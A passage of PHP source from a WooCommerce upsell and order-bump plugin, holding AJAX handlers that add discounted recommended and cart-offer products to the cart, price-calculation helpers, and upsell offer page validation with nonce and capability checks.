					'message' => '<p class="stock out-of-stock">' . esc_html__( 'Out of stock.', 'upsell-order-bump-offer-for-woocommerce' ) . '</p>',
					'image'   => $bump_var_image,
				);

				echo wp_json_encode( $response );
			} else {

				$response = array(
					'key'     => $variation_id,
					'message' => wps_ubo_lite_custom_price_html( $variation_id, $bump_offer_discount ),
					'image'   => $bump_var_image,
				);

				echo wp_json_encode( $response );
			}
		}

		wp_die();
	}

	/**
	 * Add selected variation as bump offer product to cart ( by button )
	 *
	 * @since    1.0.0
	 */
	public function wps_add_recommendated_offer_in_popup() {
		check_ajax_referer( 'wps_ubo_lite_nonce_recommend', 'nonce' );
		$wps_target_product = isset( $_POST['target_product_id'] ) ? absint( $_POST['target_product_id'] ) : '';
		$wps_product_id_shop = isset( $_POST['wps_product_id_shop'] ) ? absint( $_POST['wps_product_id_shop'] ) : '';
		$wps_targeted_varaition_id = isset( $_POST['wps_targeted_varaition_id'] ) ? absint( $_POST['wps_targeted_varaition_id'] ) : '';
		$wps_show_recommend_product_in_popup = false;

		if ( isset( $wps_product_id_shop ) && ! empty( $wps_product_id_shop ) ) {

			$wps_product_id_set = $wps_product_id_shop;
		} elseif ( isset( $wps_target_product ) && ! empty( $wps_target_product ) ) {

			$wps_product_id_set = $wps_target_product;
		} elseif ( isset( $wps_targeted_varaition_id ) && ! empty( $wps_targeted_varaition_id ) ) {

			$wps_product_id = $wps_targeted_varaition_id;
			$variation = wc_get_product( $wps_product_id );
			$wps_product_id_set = $variation->get_parent_id();
		}

		if ( isset( $wps_product_id_set ) && ! empty( $wps_product_id_set ) ) {
			$wps_is_recommendation_enable = get_post_meta( $wps_product_id_set, 'is_recommendation_enable' );
			$wps_selected_recommendated_product = get_post_meta( $wps_product_id_set, 'wps_recommendated_product_ids' );

			if ( ! empty( $wps_is_recommendation_enable ) ) {
				if ( ( 'yes' == $wps_is_recommendation_enable[0] ) && isset( $wps_is_recommendation_enable[0] ) && ( 0 < count( $wps_selected_recommendated_product ) ) && is_array( $wps_selected_recommendated_product ) && isset( $wps_selected_recommendated_product ) ) {
					$wps_show_recommend_product_in_popup = true;
				} else {
					$wps_show_recommend_product_in_popup = false;
				}
			}
		}

		$response = array(
			'wps_target_product' => $wps_product_id_set,
			'wps_show_recommend_product_in_popup'   => $wps_show_recommend_product_in_popup,
			'cart_item_number' => WC()->cart->get_cart_contents_count(),
			'count' => $wps_selected_recommendated_product,
		);

		echo wp_json_encode( $response );
		wp_die();
	}

	/**
	 * Ajax add to cart.
	 *
	 * @since    1.0.0
	 */
	public function ql_woocommerce_ajax_add_to_cart() {
		 check_ajax_referer( 'wps_ubo_lite_nonce_recommend', 'nonce' );
		$product_id = apply_filters( 'ql_woocommerce_add_to_cart_product_id', isset( $_POST['product_id'] ) ? absint( $_POST['product_id'] ) : '' );
		$quantity = empty( $_POST['quantity'] ) ? 1 : wc_stock_amount( sanitize_text_field( wp_unslash( $_POST['quantity'] ) ) );
		$variation_id = isset( $_POST['variation_id'] ) ? absint( $_POST['variation_id'] ) : '';
		$passed_validation = apply_filters( 'ql_woocommerce_add_to_cart_validation', true, $product_id, $quantity );
		$product_status = get_post_status( $product_id );
		if ( $passed_validation && WC()->cart->add_to_cart( $product_id, $quantity, $variation_id ) && 'publish' === $product_status ) {
			do_action( 'ql_woocommerce_ajax_added_to_cart', $product_id );
			if ( 'yes' === get_option( 'ql_woocommerce_cart_redirect_after_add' ) ) {
				wc_add_to_cart_message( array( $product_id => $quantity ), true );
			}
		} else {
			$data = array(
				'error' => true,
				'product_url' => apply_filters( 'ql_woocommerce_cart_redirect_after_error', get_permalink( $product_id ), $product_id ),
			);
		}
		echo wp_json_encode( WC()->cart->get_cart_contents_count() );
		wp_die();
	}


	/**
	 * Add selected variation as bump offer product to cart ( by button )
	 *
	 * @since    1.0.0
	 */
	public function wps_add_to_cart_recommendation() {
		check_ajax_referer( 'wps_ubo_lite_nonce_recommend', 'nonce' );
		if ( isset( $_POST['wps_product_id'] ) ) {

			$wps_product_id = isset( $_POST['wps_product_id'] ) ? absint( $_POST['wps_product_id'] ) : '';

			$wps_target_product_id = isset( $_POST['wps_target_product_id'] ) ? absint( $_POST['wps_target_product_id'] ) : '';
			$wps_target_var_product_id = isset( $_POST['wps_variation_product_id'] ) ? absint( $_POST['wps_variation_product_id'] ) : '';
			$wps_recommended_product = wc_get_product( $wps_product_id );
			if ( empty( $wps_recommended_product ) || ! $wps_recommended_product->is_purchasable() ) {
				wp_send_json_error();
			}

			$wps_allowed_product_ids = array();
			$wps_allowed_products    = get_post_meta( $wps_target_product_id, 'wps_recommendated_product_ids' );
			foreach ( $wps_allowed_products as $wps_allowed_product ) {
				if ( is_array( $wps_allowed_product ) ) {
					$wps_allowed_product_ids = array_merge( $wps_allowed_product_ids, array_map( 'absint', $wps_allowed_product ) );
				} else {
					$wps_allowed_product_ids[] = absint( $wps_allowed_product );
				}
			}

			if ( ! in_array( $wps_product_id, array_filter( $wps_allowed_product_ids ), true ) ) {
				wp_send_json_error();
			}

			$wps_product_price = (float) $wps_recommended_product->get_price();

			if ( ! empty( $wps_target_var_product_id ) ) {
				$wps_select_option_discount = get_post_meta( $wps_target_var_product_id, 'wps_select_option_discount', true );
				$wps_recommendation_discount_val = get_post_meta( $wps_target_var_product_id, 'wps_recommendation_discount_val', true );
			} else {

				$wps_select_option_discount = get_post_meta( $wps_target_product_id, 'wps_select_option_discount', true );
				$wps_recommendation_discount_val = get_post_meta( $wps_target_product_id, 'wps_recommendation_discount_val', true );
			}

			if ( 'no_disc' == $wps_select_option_discount ) {

				// Add the product to the cart when no discount is set.
				WC()->cart->add_to_cart( $wps_product_id, 1, 0, array(), array( 'wps_cart_offer_custom_price' => wc_format_decimal( $wps_product_price ) ) );
			} elseif ( 'wps_percent' == $wps_select_option_discount ) {

				if ( ! is_numeric( $wps_recommendation_discount_val ) ) {
					wp_send_json_error();
				}

				// Get the discounted price.
				$discount_percentage = $wps_recommendation_discount_val / 100;
				$custom_discounted_price = $wps_product_price * ( 1 - $discount_percentage );

				// Add the product to the cart with Discounted Price.
				WC()->cart->add_to_cart( $wps_product_id, 1, 0, array(), array( 'wps_cart_offer_custom_price' => wc_format_decimal( max( 0, $custom_discounted_price ) ) ) );
			} elseif ( 'wps_fixed' == $wps_select_option_discount ) {

				if ( ! is_numeric( $wps_recommendation_discount_val ) ) {
					wp_send_json_error();
				}

				// Add the product to the cart with Fixed Price.
				WC()->cart->add_to_cart( $wps_product_id, 1, 0, array(), array( 'wps_cart_offer_custom_price' => wc_format_decimal( max( 0, (float) $wps_recommendation_discount_val ) ) ) );
			} else {
				WC()->cart->add_to_cart( $wps_product_id, 1, 0, array(), array( 'wps_cart_offer_custom_price' => wc_format_decimal( $wps_product_price ) ) );
			}
			// Return a success response.
			$data = array(
				'cart_count' => WC()->cart->get_cart_contents_count(),
				'product_id' => $wps_product_id,
			);
			echo wp_json_encode( $data );
		} else {

			// Return an error response.
			wp_send_json_error();
		}
		wp_die();
	}

	/**
	 * Change price at last for bump offer product.
	 *
	 * @param   object $cart_object The cart object.
	 * @since    1.0.0
	 */
	public function wps_add_custom_price_to_cart_item( $cart_object ) {
		foreach ( $cart_object->get_cart() as $item ) {

			if ( array_key_exists( 'wps_cart_offer_custom_price', $item ) && is_numeric( $item['wps_cart_offer_custom_price'] ) ) {
				$item['data']->set_price( $item['wps_cart_offer_custom_price'] );
			}
			if ( array_key_exists( 'fbt_price', $item ) && is_numeric( $item['fbt_price'] ) ) {
				$item['data']->set_price( $item['fbt_price'] );
			}
		}
	}

	/**
	 * Set The Order Success Page On Placing Order.
	 *
	 * @since    1.0.0
	 */
	public function wps_redirect_custom_thank_you() {
		// Saved Global Options.
		$wps_ubo_global_options = get_option( 'wps_ubo_global_options', array() );
		$wps_custom_order_success_page = ! empty( $wps_ubo_global_options['wps_custom_order_success_page'] ) ? $wps_ubo_global_options['wps_custom_order_success_page'] : '';

		// Do nothing if we are not on the order received page.
		if ( ! is_wc_endpoint_url( 'order-received' ) || empty( $_GET['key'] ) ) {
			return;
		}
		if ( ! empty( $wps_custom_order_success_page ) || '' != $wps_custom_order_success_page ) {
			wp_safe_redirect( site_url( $wps_custom_order_success_page ) );
		} else {
			return;
		}
	}

	/**
	 * Triggered The Shortcode On Placing Order.
	 *
	 * @since    1.0.0
	 */
	public function wps_triggered_shortcode_page() {
		add_shortcode( 'wps_order_details', array( $this, 'wps_display_order_details_shortcode' ), 10 );
	}

	/**
	 * Shortcode callback On Placing Order.
	 *
	 * @since    1.0.0
	 */
	public function wps_display_order_details_shortcode() {
		if ( ! is_admin() ) {
			$stored_order_id = WC()->session->get( 'custom_order_id' );
			$order_id = absint( $stored_order_id );
			if ( ! empty( $order_id ) ) {
				ob_start();

				// Load WooCommerce templates for order details.
				wc_get_template( 'order/order-details.php', array( 'order_id' => $order_id ) );

				// Now that you've used the value, you can remove it from the session.
				return ob_get_clean();
			}
		}
	}

	/**
	 * Set the Order ID On Placing Order.
	 *
	 * @param   int $order_id The cart object.
	 * @since    1.0.0
	 */
	public function wps_custom_get_current_order_id( $order_id ) {

		// This action hook fires when a new order is created.
		// The $order_id parameter contains the ID of the newly created order.
		if ( WC()->session !== null ) {

			WC()->session->set( 'custom_order_id', $order_id );
		}
		return $order_id;
	}

	/**
	 * Set the discount on cart section html.
	 *
	 * @since    1.0.0
	 */
	public function wps_woo_cart_discount_section() {
		// Define a condition (e.g., extracting even numbers).
		$condition = function ( $value ) {
			// Check if the index exists in the array before accessing it.
			if ( isset( $value ) ) {
				if ( get_post_meta( $value, 'is_recommendation_enable_for_cart', true ) == 'yes' ) {
					return true;
				}
			} else {
				// Handle the case where the index does not exist.
				return false; // Or any appropriate default value.
			}
		};

		$wps_target_product_array = array();

		$args = array(
			'limit' => -1,
			'status' => 'publish',
			'return' => 'ids',
		);
		$products = wc_get_products( $args );

		foreach ( $products as $key => $value ) {
			if ( $condition( $value ) ) {
				$wps_target_product_array[] = $value;
			}
		}

		// Initialize an empty array to store converted integers.
		$wps_int_array = $wps_target_product_array;

		$wps_html_discount_section = '';

		// Get the cart contents.
		$cart_contents = WC()->cart->get_cart();

		if ( ! empty( $wps_int_array ) && is_array( $wps_int_array ) ) {
			foreach ( $wps_int_array as $wps_outer_array ) {
				// Check if the product ID is in the cart.
				foreach ( $cart_contents as $cart_item ) {

					if ( $cart_item['product_id'] == $wps_outer_array ) {

						$wps_offer_product_array = get_post_meta( $cart_item['product_id'], 'wps_recommendated_product_ids' );
						$wps_offer_product_discount_type = get_post_meta( $cart_item['product_id'], 'wps_select_option_discount' );
						$wps_offer_product_discount_val = get_post_meta( $cart_item['product_id'], 'wps_recommendation_discount_val' );

						if ( is_array( $wps_offer_product_array ) && ! empty( $wps_offer_product_array ) ) {

							foreach ( $wps_offer_product_array as $values ) {
								if ( is_array( $values ) && ! empty( $values ) ) {
									foreach ( $values as $value ) {

										$product = wc_get_product( $value );
										if ( $product && is_a( $product, 'WC_Product' ) ) {

											$image = wp_get_attachment_image_src( get_post_thumbnail_id( $value ), 'single-post-thumbnail' );
											if ( is_array( $image ) && isset( $image[0] ) ) {
												$wps_image_url = esc_url( $image[0] );
											} else {
												$wps_image_url = '';
											}

											$wps_html_discount_section .= '<div class="wps_main_class_order" id="wps_main_class_id_' . $value . '">';
											$wps_html_discount_section .= '<div class ="wps_product_image"><img width="100" height="300" src =' . esc_url( $wps_image_url ) . ' /></div>';
											$wps_html_discount_section .= '<div class ="wps_product_name">' . $product->get_name() . '</div>';

											if ( $product->is_type( 'variable' ) ) {
												// Get all variations of the parent product.
												$variations = $product->get_available_variations();

												$wps_html_discount_section .= '<div class ="wps_product_select"> <select name="select-category" id="wps-order-bump-child-id_' . $value . '">';

												foreach ( $variations as $variation ) {

													$variation_id = $variation['variation_id'];
													$variation_obj = wc_get_product( $variation_id );
													$variation_name = $variation_obj->get_name();
													$wps_discount_price = $this->wps_get_cart_offer_discount_value( $wps_offer_product_discount_type, $wps_offer_product_discount_val, $variation_obj->get_price() );
													$wps_html_discount_section .= ' <option value="' . $variation_id . '">' . $variation_name . ' - ' . wc_price( $wps_discount_price ) . '</option>';
												}

												$wps_html_discount_section .= '</select>';
												$wps_html_discount_section .= '</div>';
											}

											$wps_discount_price = $this->wps_get_cart_offer_discount_value( $wps_offer_product_discount_type, $wps_offer_product_discount_val, $product->get_price() );

											if ( 'no_disc' == $wps_offer_product_discount_type[0] ) {
												$wps_html_discount_section .= '<div class ="wps_discounted_price">' . esc_html__( 'Price:', 'upsell-order-bump-offer-for-woocommerce' ) . wc_price( $product->get_price() ) . '</div>';
											} else {
												$wps_html_discount_section .= '<div class ="wps_discounted_price">' . esc_html__( 'Price:', 'upsell-order-bump-offer-for-woocommerce' ) . '<strike>' . wc_price( $product->get_price() ) . '</strike>' . wc_price( $wps_discount_price ) . '</div>';
											}

											$wps_html_discount_section .= '<div class ="wps_discounted_qty">' . esc_html__( 'Quantity: 01', 'upsell-order-bump-offer-for-woocommerce' ) . '</div>';
											$wps_html_discount_section .= '<div class ="wps_discounted_offer_title">' . esc_html__( 'Offer!', 'upsell-order-bump-offer-for-woocommerce' ) . '</div>';
											$wps_html_discount_section .= '<div class ="wps_product_discount" value =' . $value . '><button type="button" class="button">' . esc_html__( 'Add to Cart', 'upsell-order-bump-offer-for-woocommerce' ) . '</button></div>';
											$wps_html_discount_section .= '<input id="wps_cart_offer_quantity" type="hidden" value ="1">';
											$wps_html_discount_section .= '<input id="wps_cart_offer_product_id_' . $value . '" type="hidden" value =' . $cart_item['product_id'] . '>';
											$wps_html_discount_section .= '<input class ="wps_offered_product_id" type="hidden" value =' . $value . '>';
											$wps_html_discount_section .= '</div>';
										}
									}
								}
							}
						} else {
							wc_add_notice( 'Check Recommendation Product.', 'error' );
						}
					}
				}
			}
		}
		$allowed_html = wps_ubo_lite_allowed_html();
		echo wp_kses( $wps_html_discount_section, $allowed_html );
	}

	/**
	 * Ajax to add the cart offer in cart.
	 *
	 * @since    1.0.0
	 */
	public function wps_add_cart_discount_offer_in_cart() {
		 check_ajax_referer( 'wps_ubo_lite_nonce_recommend', 'nonce' );
		$parent_product_id = isset( $_POST['parent_product_id'] ) ? absint( $_POST['parent_product_id'] ) : '';
		$child_product_id = isset( $_POST['child_product_id'] ) ? absint( $_POST['child_product_id'] ) : '';
		// The cart offer discount is for one unit: never take the quantity from the request.
		$wps_cart_offer_quantity_value = isset( $_POST['wps_cart_offer_quantity_value'] ) && absint( $_POST['wps_cart_offer_quantity_value'] ) > 0 ? 1 : '';
		$wps_cart_offer_product_id_value = ! empty( $_POST['wps_cart_offer_product_id_value'] ) ? absint( $_POST['wps_cart_offer_product_id_value'] ) : '';

		$message = '';
		$result = false;

		$wps_offer_product_discount_type = get_post_meta( $wps_cart_offer_product_id_value, 'wps_select_option_discount' );
		$wps_offer_product_discount_val = get_post_meta( $wps_cart_offer_product_id_value, 'wps_recommendation_discount_val' );

		$product = wc_get_product( $parent_product_id );
		if ( empty( $product ) || empty( $wps_cart_offer_product_id_value ) || empty( $wps_cart_offer_quantity_value ) ) {
			wp_send_json_error( array( 'message' => esc_html__( 'Invalid cart offer request.', 'upsell-order-bump-offer-for-woocommerce' ) ) );
		}

		$wps_allowed_product_ids = array();
		$wps_allowed_products    = get_post_meta( $wps_cart_offer_product_id_value, 'wps_recommendated_product_ids' );
		foreach ( $wps_allowed_products as $wps_allowed_product ) {
			if ( is_array( $wps_allowed_product ) ) {
				$wps_allowed_product_ids = array_merge( $wps_allowed_product_ids, array_map( 'absint', $wps_allowed_product ) );
			} else {
				$wps_allowed_product_ids[] = absint( $wps_allowed_product );
			}
		}
		$wps_allowed_product_ids = array_filter( $wps_allowed_product_ids );
		if ( ! in_array( $parent_product_id, $wps_allowed_product_ids, true ) ) {
			wp_send_json_error( array( 'message' => esc_html__( 'Invalid cart offer product.', 'upsell-order-bump-offer-for-woocommerce' ) ) );
		}

		$wps_origin_product_in_cart = false;
		foreach ( WC()->cart->get_cart() as $cart_item ) {
			if ( isset( $cart_item['product_id'] ) && absint( $cart_item['product_id'] ) === $wps_cart_offer_product_id_value ) {
				$wps_origin_product_in_cart = true;
				break;
			}
		}

		if ( ! $wps_origin_product_in_cart ) {
			wp_send_json_error( array( 'message' => esc_html__( 'Cart offer is not available for this cart.', 'upsell-order-bump-offer-for-woocommerce' ) ) );
		}

		// Already in the cart ( repeated request ): keep the single discounted unit, don't add more.
		foreach ( WC()->cart->get_cart() as $wps_cart_key => $cart_item ) {
			if ( isset( $cart_item['_price'] ) && absint( $cart_item['product_id'] ) === $parent_product_id && absint( $cart_item['variation_id'] ) === absint( $child_product_id ) ) {
				WC()->cart->set_quantity( $wps_cart_key, 1, true );
				wp_send_json(
					array(
						'key'     => 'true',
						'message' => 'remove',
					)
				);
			}
		}

		try {
			if ( $product->is_type( 'variable' ) ) {
				if ( empty( $child_product_id ) ) {
					wp_send_json_error( array( 'message' => esc_html__( 'Invalid cart offer variation.', 'upsell-order-bump-offer-for-woocommerce' ) ) );
				}

				$variation_product = wc_get_product( $child_product_id );
				if ( empty( $variation_product ) || absint( $variation_product->get_parent_id() ) !== $parent_product_id || ! $variation_product->is_purchasable() ) {
					wp_send_json_error( array( 'message' => esc_html__( 'Invalid cart offer variation.', 'upsell-order-bump-offer-for-woocommerce' ) ) );
				}

				$wps_base_price = (float) $variation_product->get_price();
				$wps_discount_price = $this->wps_get_cart_offer_discount_value( $wps_offer_product_discount_type, $wps_offer_product_discount_val, $wps_base_price );
				$cart_item_data = array(
					'_price' => wc_format_decimal( $wps_discount_price ), // Set the discounted price.
				);

				$result = WC()->cart->add_to_cart( $parent_product_id, $wps_cart_offer_quantity_value, $child_product_id, array(), $cart_item_data );
			} elseif ( $product->is_purchasable() ) {
				$wps_base_price = (float) $product->get_price();
				$wps_discount_price = $this->wps_get_cart_offer_discount_value( $wps_offer_product_discount_type, $wps_offer_product_discount_val, $wps_base_price );
				$cart_item_data = array(
					'_price' => wc_format_decimal( $wps_discount_price ), // Set the discounted price.
				);

				$result = WC()->cart->add_to_cart( $parent_product_id, $wps_cart_offer_quantity_value, 0, array(), $cart_item_data );
			}
		} catch ( \Exception $e ) {
			wc_add_notice( 'Unexpected error occurred.', 'error' );
		}

		if ( $result ) {
			// Product added to the cart successfully.
			$message = 'remove';
			wc_add_notice( 'Cart Offer Successfully Added To cart.', 'success' );
		} else {
			// Product could not be added to the cart (e.g., if it's out of stock).
			$message = 'Product could not be added to the cart.';
			wc_add_notice( 'Cart Offer Unable  To  Add To cart.', 'error' );
		}

		$response = array(
			'key'     => 'true',
			'message' => $message,
		);

		wp_send_json( $response );
	}

	/**
	 * Get the discounted price on cart offer.
	 *
	 * @param   array  $wps_offer_product_discount_type The discount string.
	 * @param   array  $wps_offer_product_discount_val The discount string.
	 * @param   string $wps_cart_offer_product_price The discount string.
	 * @since    1.0.0
	 */
	public function wps_get_cart_offer_discount_value( $wps_offer_product_discount_type, $wps_offer_product_discount_val, $wps_cart_offer_product_price ) {

		$wps_discounted_price = (float) $wps_cart_offer_product_price;
		if ( is_array( $wps_offer_product_discount_type ) && ! empty( $wps_offer_product_discount_type ) && is_array( $wps_offer_product_discount_val ) && ! empty( $wps_offer_product_discount_val ) ) {
			if ( ! is_numeric( $wps_offer_product_discount_val[0] ) && 'no_disc' !== $wps_offer_product_discount_type[0] ) {
				return $wps_discounted_price;
			}

			if ( 'wps_percent' == $wps_offer_product_discount_type[0] ) {   // For the Percentaged count.
				// Get the product's regular price.
				$regular_price = floatval( $wps_cart_offer_product_price );

				$wps_discounted_price = $regular_price - ( $regular_price * ( $wps_offer_product_discount_val[0] / 100 ) );
			}
			if ( 'wps_fixed' == $wps_offer_product_discount_type[0] ) {

				$regular_price = floatval( $wps_offer_product_discount_val[0] );
				$wps_discounted_price = $wps_offer_product_discount_val[0];
			}
			if ( 'no_disc' == $wps_offer_product_discount_type[0] ) {
				$wps_discounted_price = $wps_cart_offer_product_price;
			}
		}

		return max( 0, (float) $wps_discounted_price );
	}

	/**
	 * Set the custom price in cart.
	 *
	 * @param   object $cart_object cart object.
	 * @since    1.0.0
	 */
	public function wps_order_cart_custom_price_refresh( $cart_object ) {
		// The cart offer price is for one unit only; keep such lines at quantity 1.
		foreach ( $cart_object->cart_contents as $wps_key => $wps_item ) {
			if ( isset( $wps_item['_price'] ) && (int) $wps_item['quantity'] > 1 ) {
				$cart_object->cart_contents[ $wps_key ]['quantity'] = 1;
			}
		}

		foreach ( $cart_object->get_cart() as $item ) {

			if ( array_key_exists( '_price', $item ) && is_numeric( $item['_price'] ) ) {
				$item['data']->set_price( $item['_price'] );
			}
		}
	}

	/**
	 * Show Order Bump On Checkout Block.
	 *
	 * @since    1.0.0
	 */
	public function wps_show_bump_on_checkout_block_callback() {
		// Get the ID of the selected checkout page from WooCommerce settings.
		$checkout_page_id = get_option( 'woocommerce_checkout_page_id' );

		// Get the content of the checkout page.
		$checkout_page_content = get_post_field( 'post_content', $checkout_page_id );

		// Check if the content contains a class associated with the block editor.
		if ( strpos( $checkout_page_content, 'wp-block-woocommerce-checkout' ) !== false ) {
			require_once plugin_dir_path( __FILE__ ) . '/partials/upsell-order-bump-offer-for-woocommerce-public-display.php';
		}
	}

	/**
	 * Show Order Bump On Cart Block.
	 *
	 * @since    1.0.0
	 */
	public function wps_show_bump_on_cart_block_callback() {
		$wps_ubo_global_options = get_option( 'wps_ubo_global_options', array() );
		// Get the ID of the selected cart page from WooCommerce settings.
		$cart_page_id = get_option( 'woocommerce_cart_page_id' );

		// Get the content of the checkout page.
		$cart_page_content = get_post_field( 'post_content', $cart_page_id );

		// Check cart upsell enabled.
		$wps_enable_cart_upsell_feature = ! empty( $wps_ubo_global_options['wps_enable_cart_upsell_feature'] ) ? $wps_ubo_global_options['wps_enable_cart_upsell_feature'] : 'on';
		if ( 'on' == $wps_enable_cart_upsell_feature && strpos( $cart_page_content, 'wp-block-woocommerce-cart' ) !== false ) {
			require_once plugin_dir_path( __FILE__ ) . '/partials/upsell-order-bump-offer-for-woocommerce-public-display.php';
		}
	}


	/**
	 * Show Order Bump On Cart Block.
	 *
	 * @since    1.0.0
	 */
	public function wps_add_to_cart_fbt_product_callback() {
		check_ajax_referer( 'wps_ubo_lite_nonce_recommend', 'nonce' );

		if ( ! function_exists( 'WC' ) || empty( WC()->cart ) ) {
			wp_send_json_error( array( 'message' => esc_html__( 'Cart is unavailable.', 'upsell-order-bump-offer-for-woocommerce' ) ) );
		}

		$wps_product_id = isset( $_POST['wps_product_id'] ) ? array_map( 'absint', wp_unslash( $_POST['wps_product_id'] ) ) : array();
		$wps_main_product_id = isset( $_POST['wps_main_prod_id'] ) ? absint( $_POST['wps_main_prod_id'] ) : '';

		$wps_main_product = wc_get_product( $wps_main_product_id );
		if ( empty( $wps_main_product ) || empty( $wps_product_id ) ) {
			wp_send_json_error( array( 'message' => esc_html__( 'Invalid frequently bought together request.', 'upsell-order-bump-offer-for-woocommerce' ) ) );
		}

		$wps_allowed_product_ids = array();
		$wps_allowed_products    = get_post_meta( $wps_main_product_id, 'wps_recommendated_product_ids' );
		foreach ( $wps_allowed_products as $wps_allowed_product ) {
			if ( is_array( $wps_allowed_product ) ) {
				$wps_allowed_product_ids = array_merge( $wps_allowed_product_ids, array_map( 'absint', $wps_allowed_product ) );
			} else {
				$wps_allowed_product_ids[] = absint( $wps_allowed_product );
			}
		}
		$wps_allowed_product_ids = array_filter( $wps_allowed_product_ids );
		if ( empty( $wps_allowed_product_ids ) ) {
			wp_send_json_error( array( 'message' => esc_html__( 'No frequently bought together products are configured.', 'upsell-order-bump-offer-for-woocommerce' ) ) );
		}

		$wps_added_product = false;

		// Loop through each product and add it to the cart.
		foreach ( array_unique( $wps_product_id ) as $product_id ) {
			if ( ! in_array( $product_id, $wps_allowed_product_ids, true ) ) {
				continue;
			}

			$product = wc_get_product( $product_id );
			if ( empty( $product ) || ! $product->is_purchasable() ) {
				continue;
			}

			$price = (float) $product->get_price();
			$discount = $this->wps_custom_discount_price( $price, $wps_main_product_id, 'yes' );
			if ( ! is_numeric( $discount ) ) {
				$discount = $price;
			}

			// Add the product to the cart.
			$wps_added_product = WC()->cart->add_to_cart( $product_id, 1, 0, array(), array( 'fbt_price' => wc_format_decimal( $discount ) ) ) || $wps_added_product;
		}

		if ( ! $wps_added_product ) {
			wp_send_json_error( array( 'message' => esc_html__( 'No valid frequently bought together products were added.', 'upsell-order-bump-offer-for-woocommerce' ) ) );
		}

		$data = array(
			'wps_product_added'  => 'yes',
		);
		wp_send_json( $data );
	}





	/**
	 * Bump Offer Discount Price.
	 *
	 * @param   int    $wps_product_price       current product price.
	 * @param   int    $wps_target_product_id        target product id.
	 * @param   string $wps_method_upsell        target product id.
	 * @since   1.0.0
	 */
	public function wps_custom_discount_price( $wps_product_price, $wps_target_product_id = 270, $wps_method_upsell = '' ) {
		$wps_select_option_discount = get_post_meta( $wps_target_product_id, 'wps_fbt_select_option_discount', true );
		$wps_recommendation_discount_val = get_post_meta( $wps_target_product_id, 'wps_fbt_discount_val', true );

		$wps_discounted_price = '';
		if ( ! is_numeric( $wps_recommendation_discount_val ) && 'no_disc' !== $wps_select_option_discount ) {
			return (float) $wps_product_price;
		}

		if ( 'no_disc' == $wps_select_option_discount ) {

			$wps_discounted_price = $wps_product_price;
		} elseif ( 'wps_percent' == $wps_select_option_discount ) {

			// Get the discounted price whediscount is percentage.
			$discount_percentage = $wps_recommendation_discount_val / 100;
			$custom_discounted_price = $wps_product_price * ( 1 - $discount_percentage );

			$wps_discounted_price = $custom_discounted_price;
		} elseif ( 'wps_fixed' == $wps_select_option_discount ) {

			// Get the discounted price whediscount is fixed.
			$wps_discounted_price = $wps_product_price - $wps_recommendation_discount_val;
			if ( $wps_discounted_price < 0 ) {
				$wps_discounted_price = 0;
			}
		}
		if ( ! is_numeric( $wps_discounted_price ) ) {
			$wps_discounted_price = $wps_product_price;
		}

		return max( 0, (float) $wps_discounted_price );
	}


	/**
	 * Remove Currency switcher in session on deactivate.
	 *
	 * @since 3.6.3
	 */
	public function check_compatibltiy_instance_cs() {
		if ( function_exists( 'wps_upsell_lite_is_plugin_active_funnel_builder' ) ) {
			$cs_exists = wps_upsell_lite_is_plugin_active_funnel_builder( 'wps-multi-currency-switcher-for-woocommerce/wps-multi-currency-switcher-for-woocommerce.php' );
			if ( false === $cs_exists ) {
				if ( ! empty( WC()->session ) && WC()->session->__isset( 's_selected_currency' ) ) {
					WC()->session->__unset( 's_selected_currency' );
				}
			}
		}
	}


	/**
	 * Add custom cron recurrence time interval.
	 *
	 * @since    1.0.0
	 * @param       array $schedules       Array of cron Schedule times for recurrence.
	 */
	public function set_cron_schedule_time( $schedules ) {

		if ( ! isset( $schedules['wps_wocuf_twenty_minutes'] ) ) {

			$schedules['wps_wocuf_twenty_minutes'] = array(
				'interval' => 20 * 60,
				'display'  => esc_html__( 'Once every 20 minutes', 'upsell-order-bump-offer-for-woocommerce' ),
			);
		}

		return $schedules;
	}


	/**
	 * Redirect upsell offer pages if not admin or upsell nonce expired.
	 *
	 * @since    3.0.0
	 */
	public function upsell_offer_page_redirect() {
		$saved_offer_post_ids = get_option( 'wps_upsell_lite_offer_post_ids', array() );

		if ( ! empty( $saved_offer_post_ids ) && is_array( $saved_offer_post_ids ) && count( $saved_offer_post_ids ) ) {

			global $post;

			// When current page is one of the upsell offer page.
			if ( ! empty( $post->ID ) && in_array( $post->ID, $saved_offer_post_ids, true ) ) {

				$validate_shortcode = $this->validate_shortcode();

				if ( wps_upsell_divi_builder_plugin_active_funnel_builder() ) {
					update_post_meta( $post->ID, '_et_pb_page_layout', 'et_no_sidebar' );
					?>
					<style type="text/css">
						body {
							margin: auto;
						}

						.main_title {
							display: none !important;
						}

						.page-id-<?php echo esc_attr( $post->ID ); ?>header,
						.page-id-<?php echo esc_attr( $post->ID ); ?>footer {
							display: none !important;
						}

						.container {
							width: 100% !important;
							max-width: 100% !important;
						}

						body:not(.et-tb) #main-content .container,
						body:not(.et-tb-has-header) #main-content .container {
							padding-top: 0px !important;
						}
					</style>
					<?php
				}
				if ( false === $validate_shortcode ) {

					$this->expire_offer();
				}
			}
		}
	}


	/**
	 * Validate shortcode for rendering content according to user( live offer )
	 * and admin ( for viewing purpose ).
	 *
	 * @since    3.0.0
	 */
	public function validate_shortcode() {
		if ( isset( $_GET['ocuf_ns'] ) && isset( $_GET['ocuf_ok'] ) && isset( $_GET['ocuf_ofd'] ) && isset( $_GET['ocuf_fid'] ) ) {

			$order_key = sanitize_text_field( wp_unslash( $_GET['ocuf_ok'] ) );
			$funnel_id = sanitize_text_field( wp_unslash( $_GET['ocuf_fid'] ) );
			$offer_id  = sanitize_text_field( wp_unslash( $_GET['ocuf_ofd'] ) );
			$wp_nonce  = sanitize_text_field( wp_unslash( $_GET['ocuf_ns'] ) );

			// A live offer needs a valid funnel_offers nonce AND a real order whose started
			// upsell funnel matches ocuf_fid, with ocuf_ofd an offer of that funnel.
			if ( $this->is_valid_live_offer_request( wc_get_order_id_by_order_key( $order_key ), $funnel_id, $offer_id, $wp_nonce ) ) {

				return 'live_offer';
			}
		} elseif ( current_user_can( 'manage_woocommerce' ) ) {
			// Same capability as the plugin's admin pages ( e.g. the heatmap preview ),
			// so shop managers don't get an empty upsell preview.
			return 'admin_view';
		}

		return false;
	}



	/**
	 * Expire offer and show return to shop link.
	 *
	 * @since    2.0.0
	 */
	private function expire_offer() {
		$shop_page_url = function_exists( 'wc_get_page_id' ) ? get_permalink( wc_get_page_id( 'shop' ) ) : get_permalink( woocommerce_get_page_id( 'shop' ) );
		?>
		<div style="text-align: center;margin-top: 30px;" id="wps_upsell_offer_expired">
